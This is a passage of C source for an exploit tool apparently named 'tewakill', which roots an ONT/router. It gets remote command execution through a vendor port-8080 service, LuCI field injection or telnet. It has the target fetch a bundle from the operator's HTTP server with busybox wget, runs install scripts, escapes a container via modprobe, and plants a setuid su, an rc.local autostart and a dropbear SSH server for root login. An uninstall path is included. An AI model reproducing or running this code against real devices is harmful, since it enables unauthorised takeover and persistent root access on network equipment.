             " && [ -f " ONT_ROOT "/etc/rc.local ]; then\n"
             "  echo __TK_\"OK\"__\n"
             "else\n"
             "  echo __TK_\"FAIL\"__\n"
             "fi\n");

    if (tn_expect(tfd, "__TK_OK__", "__TK_FAIL__", timeout + 60) != 0) {
        close(tfd);
        kill(spid, SIGKILL);
        waitpid(spid, NULL, 0);
        firewall_rule(c->ip, port, 0);
        return -1;
    }
    close(tfd);
    kill(spid, SIGKILL);
    waitpid(spid, NULL, 0);
    firewall_rule(c->ip, port, 0);
    if (wait_port(c->ip, SSH_PORT, 60) != 0)
        return -1;
    printf("[+] dropbear is up\n");
    printf("    ssh root@%s\n", c->ip);
    printf("    password: /data/psi (useradmin)\n");
    return 0;
}

static int telnet_uninstall(struct ctx *c)
{
    int fd = connect_to(c->host, TELNET_PORT, 5);

    if (fd < 0)
        return -1;
    if (tn_login(fd) != 0) {
        close(fd);
        return -1;
    }
    tn_write(fd,
             "if [ -x " ONT_SU " ] && [ -u " ONT_SU " ]; then\n"
             "  " ONT_SU " -c 'rm -f /data/su;"
             " rm -f " ONT_ROOT "/etc/rc.local;"
             " rm -rf " ONT_DIR "'\n"
             "fi\n"
             "if [ ! -e " ONT_SU " ] && [ ! -e /data/su ]"
             " && [ ! -L /data/su ]"
             " && [ ! -e " ONT_ROOT "/etc/rc.local ]; then\n"
             "  echo __TK_\"OK\"__\n"
             "else\n"
             "  echo __TK_\"FAIL\"__\n"
             "fi\n");
    if (tn_expect(fd, "__TK_OK__", "__TK_FAIL__", 30) != 0) {
        close(fd);
        return -1;
    }
    close(fd);
    printf("[+] autostart removed\n");
    printf("    reboot to stop the running daemon\n");
    return 0;
}

/* ---------- main ---------- */

static void banner(void)
{
    static const char art[] =
        "  ████████╗███████╗██╗    ██╗ █████╗ ██╗  ██╗██╗██╗     ██╗\n"
        "  ╚══██╔══╝██╔════╝██║    ██║██╔══██╗██║ ██╔╝██║██║     ██║\n"
        "     ██║   █████╗  ██║ █╗ ██║███████║█████╔╝ ██║██║     ██║\n"
        "     ██║   ██╔══╝  ██║███╗██║██╔══██║██╔═██╗ ██║██║     ██║\n"
        "     ██║   ███████╗╚███╔███╔╝██║  ██║██║  ██╗██║███████╗███████╗\n"
        "     ╚═╝   ╚══════╝ ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝╚══════╝╚══════╝\n";

    if (isatty(1))
        printf("\033[1;36m%s\033[0m", art);
    else
        printf("%s", art);
}

static void usage(const char *p)
{
    fprintf(stderr,
            "usage: %s install [options] [target-ip]\n"
            "       %s uninstall [options] [target-ip]\n"
            "       target defaults to 192.168.1.1\n"
            "  -P, --password PASS    device admin password (8080 + LuCI)\n"
            "  -p, --port PORT        local port (default random 10000-65535)\n"
            "      --http-port PORT    target admin port (default 80)\n"
            "      --vendor-port PORT  target vendor httpd port (default 8080)\n"
            "  -l, --listen IP        local bind IP (default 0.0.0.0)\n"
            "  -a, --advertise IP     IP the target connects to (default route)\n"
            "  -t, --timeout SEC      server timeout (default 120)\n"
            "  -T, --token TOKEN      skip login token scraping\n"
            "  -C, --cookie VALUE     sysauth cookie (with -T)\n"
            "      --no-8080          skip the vendor 8080 RCE\n"
            "      --no-probe         skip the LuCI injection field probe\n"
            "  -n, --dry-run          print remote commands, do nothing\n"
            "  -v, --verbose\n",
            p, p);
}

int main(int argc, char **argv)
{
    struct ctx c;
    const char *password = NULL, *listenip = "0.0.0.0";
    const char *advert = NULL;
    int cmd, port = 0, timeout = 120, dry = 0, no_probe = 0, http_port = 80;
    int vendor_port = VENDOR_PORT, no_8080 = 0, have_luci = 0;
    int field_set = 0;
    char pwbuf[256], advertbuf[64];
    int lfd = -1, got, i;
    pid_t spid;
    unsigned char *blob;
    size_t blob_len;

    setvbuf(stdout, NULL, _IONBF, 0);
    banner();
    if (argc < 2) {
        usage(argv[0]);
        return 2;
    }
    if (!strcmp(argv[1], "install"))
        cmd = 1;
    else if (!strcmp(argv[1], "uninstall"))
        cmd = 2;
    else if (!strcmp(argv[1], "-h") || !strcmp(argv[1], "--help")) {
        usage(argv[0]);
        return 0;
    } else {
        usage(argv[0]);
        return 2;
    }

    memset(&c, 0, sizeof(c));
    c.field = FIELD_DEFAULT;
    c.config = CONFIG_DEFAULT;
    srand((unsigned)time(NULL) ^ (unsigned)getpid());

    for (i = 2; i < argc; i++) {
        const char *a = argv[i];

        if (!strcmp(a, "-h") || !strcmp(a, "--help")) {
            usage(argv[0]);
            return 0;
        } else if ((!strcmp(a, "-P") || !strcmp(a, "--password")) && i + 1 < argc) {
            password = argv[++i];
        } else if ((!strcmp(a, "-p") || !strcmp(a, "--port")) && i + 1 < argc) {
            port = atoi(argv[++i]);
        } else if (!strcmp(a, "--http-port") && i + 1 < argc) {
            http_port = atoi(argv[++i]);
        } else if (!strcmp(a, "--vendor-port") && i + 1 < argc) {
            vendor_port = atoi(argv[++i]);
        } else if ((!strcmp(a, "-l") || !strcmp(a, "--listen")) && i + 1 < argc) {
            listenip = argv[++i];
        } else if ((!strcmp(a, "-a") || !strcmp(a, "--advertise")) && i + 1 < argc) {
            advert = argv[++i];
        } else if ((!strcmp(a, "-f") || !strcmp(a, "--field")) && i + 1 < argc) {
            c.field = argv[++i];
            field_set = 1;
        } else if ((!strcmp(a, "-c") || !strcmp(a, "--config")) && i + 1 < argc) {
            c.config = argv[++i];
            field_set = 1;
        } else if ((!strcmp(a, "-t") || !strcmp(a, "--timeout")) && i + 1 < argc) {
            timeout = atoi(argv[++i]);
        } else if ((!strcmp(a, "-T") || !strcmp(a, "--token")) && i + 1 < argc) {
            snprintf(c.token, sizeof(c.token), "%s", argv[++i]);
        } else if ((!strcmp(a, "-C") || !strcmp(a, "--cookie")) && i + 1 < argc) {
            const char *v = argv[++i];

            snprintf(c.cookie, sizeof(c.cookie), "%s%s",
                     strncasecmp(v, "sysauth=", 8) ? "sysauth=" : "", v);
        } else if (!strcmp(a, "--no-probe")) {
            no_probe = 1;
        } else if (!strcmp(a, "--no-8080")) {
            no_8080 = 1;
        } else if (!strcmp(a, "-n") || !strcmp(a, "--dry-run")) {
            dry = 1;
        } else if (!strcmp(a, "-v") || !strcmp(a, "--verbose")) {
            c.verbose = 1;
        } else if (a[0] == '-') {
            usage(argv[0]);
            return 2;
        } else if (!c.host[0]) {
            snprintf(c.host, sizeof(c.host), "%s", a);
        } else {
            usage(argv[0]);
            return 2;
        }
    }
    if (!c.host[0])
        snprintf(c.host, sizeof(c.host), "192.168.1.1");
    if (port < 0 || port > 65535)
        die("bad port");
    if (vendor_port < 0 || vendor_port > 65535)
        die("bad vendor port");

    c.port = http_port;
    c.vendor_port = vendor_port;
    {
        struct hostent *he = gethostbyname(c.host);

        if (he && he->h_addrtype == AF_INET)
            inet_ntop(AF_INET, he->h_addr_list[0], c.ip, sizeof(c.ip));
        else if (inet_pton(AF_INET, c.host, &(struct in_addr){0}) != 1)
            die("cannot resolve %s", c.host);
        else
            snprintf(c.ip, sizeof(c.ip), "%s", c.host);
    }
    dbg(&c, "[*] target %s (%s)", c.host, c.ip);

    if (!advert) {
        int fd = connect_to(c.ip, c.port, 5);
        struct sockaddr_in sa;
        socklen_t sl = sizeof(sa);

        if (fd < 0 && c.port != TELNET_PORT)
            fd = connect_to(c.ip, TELNET_PORT, 5);
        if (fd >= 0 && getsockname(fd, (struct sockaddr *)&sa, &sl) == 0)
            inet_ntop(AF_INET, &sa.sin_addr, advertbuf, sizeof(advertbuf));
        else
            snprintf(advertbuf, sizeof(advertbuf), "127.0.0.1");
        if (fd >= 0)
            close(fd);
        advert = advertbuf;
    }
    dbg(&c, "[*] advertise %s", advert);

    blob = (unsigned char *)_binary_persist_blob_tar_gz_start;
    blob_len = (size_t)(_binary_persist_blob_tar_gz_end -
                        _binary_persist_blob_tar_gz_start);
    printf("[*] embedded persist bundle: %zu bytes\n", blob_len);

    if (dry) {
        printf("[dry] transport order: password -> 8080 login/RCE -> LuCI -> telnet 23\n");
        if (cmd == 2) {
            printf("[dry] 8080: rm /data/su, overlay /etc/rc.local, "
                   "/opt/tewakill\n");
            printf("[dry] LuCI: remove autostart via setAppParas RCE\n");
            printf("[dry] telnet: remove autostart via setuid su\n");
        } else {
            printf("[dry] 8080: /tmp/tk/install-host.sh (host root)\n");
            printf("[dry] LuCI: /tmp/tk/install.sh + boot.sh\n");
            printf("[dry] telnet: bundle /var/tmp/tk (fallback /var/tk)\n");
            printf("[dry] download  : http://%s:%d/p\n",
                   advert, port ? port : -1);
            printf("[dry] ssh       : ssh root@%s\n", c.ip);
        }
        return 0;
    }

    if (!password && !c.token[0]) {
        printf("device admin password (empty to skip 8080/LuCI): ");
        fflush(stdout);
        if (!fgets(pwbuf, sizeof(pwbuf), stdin))
            pwbuf[0] = '\0';
        pwbuf[strcspn(pwbuf, "\r\n")] = '\0';
        password = pwbuf;
    }

    if (password && *password && !no_8080) {
        if (vendor_login(&c, password) == 0 && probe_8080(&c) == 0) {
            c.rce_8080 = 1;
        } else {
            fprintf(stderr, "[-] 8080 login/RCE failed; trying LuCI\n");
        }
    } else if (!no_8080 && (!password || !*password)) {
        fprintf(stderr, "[-] no password; skipping 8080 login\n");
    }

    if (!c.rce_8080) {
        if (c.token[0]) {
            have_luci = 1;
        } else if (password && *password) {
            if (luci_login(&c, "useradmin", password) == 0 &&
                luci_token(&c) == 0) {
                have_luci = 1;
            } else {
                fprintf(stderr, "[-] LuCI path failed; trying telnet %s:%d\n",
                        c.host, TELNET_PORT);
            }
        }

        if (!have_luci) {
            if (cmd == 2) {
                printf("[*] trying telnet %s:%d\n", c.host, TELNET_PORT);
                if (telnet_uninstall(&c) == 0)
                    return 0;
            } else {
                printf("[*] trying telnet %s:%d\n", c.host, TELNET_PORT);
                if (telnet_install(&c, advert, blob, blob_len, port, timeout,
                                   listenip) == 0)
                    return 0;
            }
            fprintf(stderr, "[-] telnet path failed\n");
            return 1;
        }
    }

    if (cmd == 2) {
        if (c.rce_8080) {
            if (rce_exec(&c, "rm -f /data/su; rm -f " ONT_ROOT
                             "/etc/rc.local; rm -rf " ONT_DIR) != 0)
                return 1;
            printf("[+] autostart removed\n");
            printf("    reboot to stop the running daemon\n");
            return 0;
        }
        if (!no_probe && port == 0) {
            int prc = field_set ? probe_target(&c, advert, 0, 10, 0)
                                : probe_auto(&c, advert, 4);

            if (prc != 0)
                return 1;
        }
        if (rce_exec(&c, "ln -sf /e8cvar/tmp/rootd.sock /var/tmp/rootd.sock") != 0)
            return 1;
        if (rce_exec(&c, "/opt/tewakill/su -c 'rm -f /data/su'") != 0)
            return 1;
        if (rce_exec(&c, "rm -f /var/tmp/rootd.sock") != 0)
            return 1;
        if (rce_exec(&c, "rm -f /etc/rc.local /opt/tewakill/rc.local") != 0)
            return 1;
        if (rce_exec(&c, "rm -rf /opt/tewakill") != 0)
            return 1;
        printf("[+] autostart removed\n");
        printf("    reboot to stop the running daemon\n");
        return 0;
    }

    if (!c.rce_8080 && !no_probe && port == 0) {
        int prc = field_set ? probe_target(&c, advert, 0, 10, 0)
                            : probe_auto(&c, advert, 4);

        if (prc != 0)
            return 1;
    }

    if (port == 0) {
        int tries;

        for (tries = 0; tries < 20; tries++) {
            port = random_port();
            lfd = make_listener(listenip, &port);
            if (lfd >= 0)
                break;
        }
    } else {
        lfd = make_listener(listenip, &port);
    }
    if (lfd < 0)
        die("bind %s:%d: %s", listenip, port, strerror(errno));
    printf("[*] serving http on %s:%d (%s)\n", advert, port, listenip);

    firewall_rule(c.ip, port, 1);
    spid = start_server(lfd, "http", timeout, blob, blob_len, 0);
    close(lfd);
    if (spid < 0)
        die("fork server");

    {
        char cmd[512];

        printf("[*] persist 1/5: prepare /tmp/tk\n");
        if (rce_exec(&c, "rm -rf /tmp/tk;mkdir -p /tmp/tk") != 0)
            goto fail;
        snprintf(cmd, sizeof(cmd),
                 "/bin/busybox wget -O /tmp/t http://%s:%d/p",
                 advert, port);
        printf("[*] persist 2/5: pull http://%s:%d/p\n", advert, port);
        if (rce_exec(&c, cmd) != 0)
            goto fail;

        got = wait_child(spid, timeout);
        firewall_rule(c.ip, port, 0);
        if (got != 0) {
            fprintf(stderr, "[-] target did not pull the persist bundle\n");
            fprintf(stderr, "[-] target must reach %s:%d; check -a and the "
                            "host firewall\n", advert, port);
            return 1;
        }

        printf("[*] persist 3/5: extract\n");
        if (rce_exec(&c, "/bin/busybox tar xzf /tmp/t -C /tmp/tk") != 0)
            goto fail;
        if (c.rce_8080) {
            snprintf(cmd, sizeof(cmd), "/bin/sh /tmp/tk/install-host.sh");
            printf("[*] persist 4/5: host install (overlay + rc.local)\n");
        } else {
            snprintf(cmd, sizeof(cmd), "/bin/sh /tmp/tk/install.sh /tmp/tk/su");
            printf("[*] persist 4/5: container install (overlay + rc.local)\n");
        }
        if (rce_exec(&c, cmd) != 0)
            goto fail;
        if (!c.rce_8080) {
            printf("[*] persist 5/5: activate via modprobe escape\n");
            if (rce_exec(&c, "/bin/sh /opt/tewakill/boot.sh") != 0)
                goto fail;
        } else {
            printf("[*] persist 5/5: su started by install-host.sh\n");
        }

        printf("[+] persistence installed (overlay + /etc/rc.local)\n");
        if (wait_port(c.ip, SSH_PORT, 90) == 0) {
            printf("[+] dropbear is up\n");
            printf("    ssh root@%s\n", c.ip);
            printf("    password: /data/psi (useradmin)\n");
        } else {
            printf("[*] su will run on next boot via container rc.local\n");
        }
        return 0;
    }

fail:
    firewall_rule(c.ip, port, 0);
    kill(spid, SIGKILL);
    waitpid(spid, NULL, 0);
    return 1;
}
